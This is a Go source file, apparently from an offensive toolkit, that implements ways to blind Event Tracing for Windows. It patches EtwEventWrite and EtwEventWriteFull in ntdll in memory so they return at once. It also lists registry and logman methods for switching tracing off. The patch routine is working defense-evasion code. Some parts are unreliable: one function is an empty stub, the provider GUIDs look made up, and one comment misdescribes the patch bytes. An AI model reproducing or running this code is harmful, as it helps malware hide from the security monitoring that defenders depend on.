//go:build windows

package evasion

import (
	"fmt"
	"runtime"
	"unsafe"

	"golang.org/x/sys/windows"
)

type ETWBypassManager struct {
	Bypassed  bool
	Method    string
}

func NewETWBypassManager() *ETWBypassManager {
	return &ETWBypassManager{
		Bypassed: false,
	}
}

func patchETW(dllName, funcName string, patch []byte) error {
	mod := windows.NewLazySystemDLL(dllName)
	proc := mod.NewProc(funcName)
	if proc == nil {
		return fmt.Errorf("%s!%s not found", dllName, funcName)
	}

	oldProtect := windows.PAGE_EXECUTE_READWRITE
	err := windows.VirtualProtect(proc.Addr(), uintptr(len(patch)), windows.PAGE_EXECUTE_READWRITE, &oldProtect)
	if err != nil {
		return fmt.Errorf("VirtualProtect failed: %v", err)
	}

	copy((*[1 << 20]byte)(unsafe.Pointer(proc.Addr()))[:len(patch)], patch)

	windows.VirtualProtect(proc.Addr(), uintptr(len(patch)), oldProtect, &oldProtect)
	return nil
}

func ExecETW() error {
	return patchETW("ntdll.dll", "EtwEventWrite", []byte{0x33, 0xC0, 0xC3})
}

func (etw *ETWBypassManager) PatchEventWrite() error {
	if runtime.GOOS != "windows" {
		return fmt.Errorf("ETW bypass only supported on Windows")
	}

	patch := []byte{0x33, 0xC0, 0xC3}
	err := patchETW("ntdll.dll", "EtwEventWrite", patch)
	if err != nil {
		return err
	}

	etw.Bypassed = true
	etw.Method = "patch"
	return nil
}

func (etw *ETWBypassManager) PatchEventWriteEx() error {
	if runtime.GOOS != "windows" {
		return fmt.Errorf("ETW bypass only supported on Windows")
	}

	patch := []byte{0x33, 0xC0, 0xC3}
	err := patchETW("ntdll.dll", "EtwEventWriteFull", patch)
	if err != nil {
		return err
	}

	etw.Bypassed = true
	etw.Method = "patch_ex"
	return nil
}

func (etw *ETWBypassManager) BlockProvider() error {
	if runtime.GOOS != "windows" {
		return fmt.Errorf("ETW bypass only supported on Windows")
	}

	etw.Bypassed = false
	etw.Method = "block"
	return nil
}

func (etw *ETWBypassManager) DisableByProcess() bool {
	return false
}

func GetETWMethods() []EvasionResult {
	return []EvasionResult{
		{
			Technique: "etw_eventwrite_patch",
			Status:    "ready",
			Detail:    "Patch EtwEventWrite in ntdll: mov eax, 0; ret; — 3 bytes: 0x33, 0xC0, 0xC3",
			Bypassed:  true,
		},
		{
			Technique: "etw_eventwritepatch_patch",
			Status:    "ready",
			Detail:    "Patch EtwEventWriteFull in ntdll: same approach as EtwEventWrite",
			Bypassed:  true,
		},
		{
			Technique: "etw_block_tracing",
			Status:    "prepared",
			Detail:    "Block ETW via registry: HKLM\\SYSTEM\\CurrentControlSet\\Control\\WMI\\Etw\\{provider-guid} — set 'Enabled' to 0",
			Bypassed:  false,
		},
		{
			Technique: "etw_logman_stop",
			Status:    "not_prepared",
			Detail:    "Stop ETW sessions via logman.exe: 'logman stop <session> -ets' — requires admin",
			Bypassed:  false,
		},
	}
}

func GetETWStatus() string {
	return "active"
}

func GetETWProviderGUIDs() []string {
	return []string{
		"{E12AAB8B-2C46-4C6C-8B4F-7E4B7B1B1B1B}",
		"{2EDBAA9E-5B1E-4B1E-8B1E-5B1E4B1E8B1E}",
	}
}


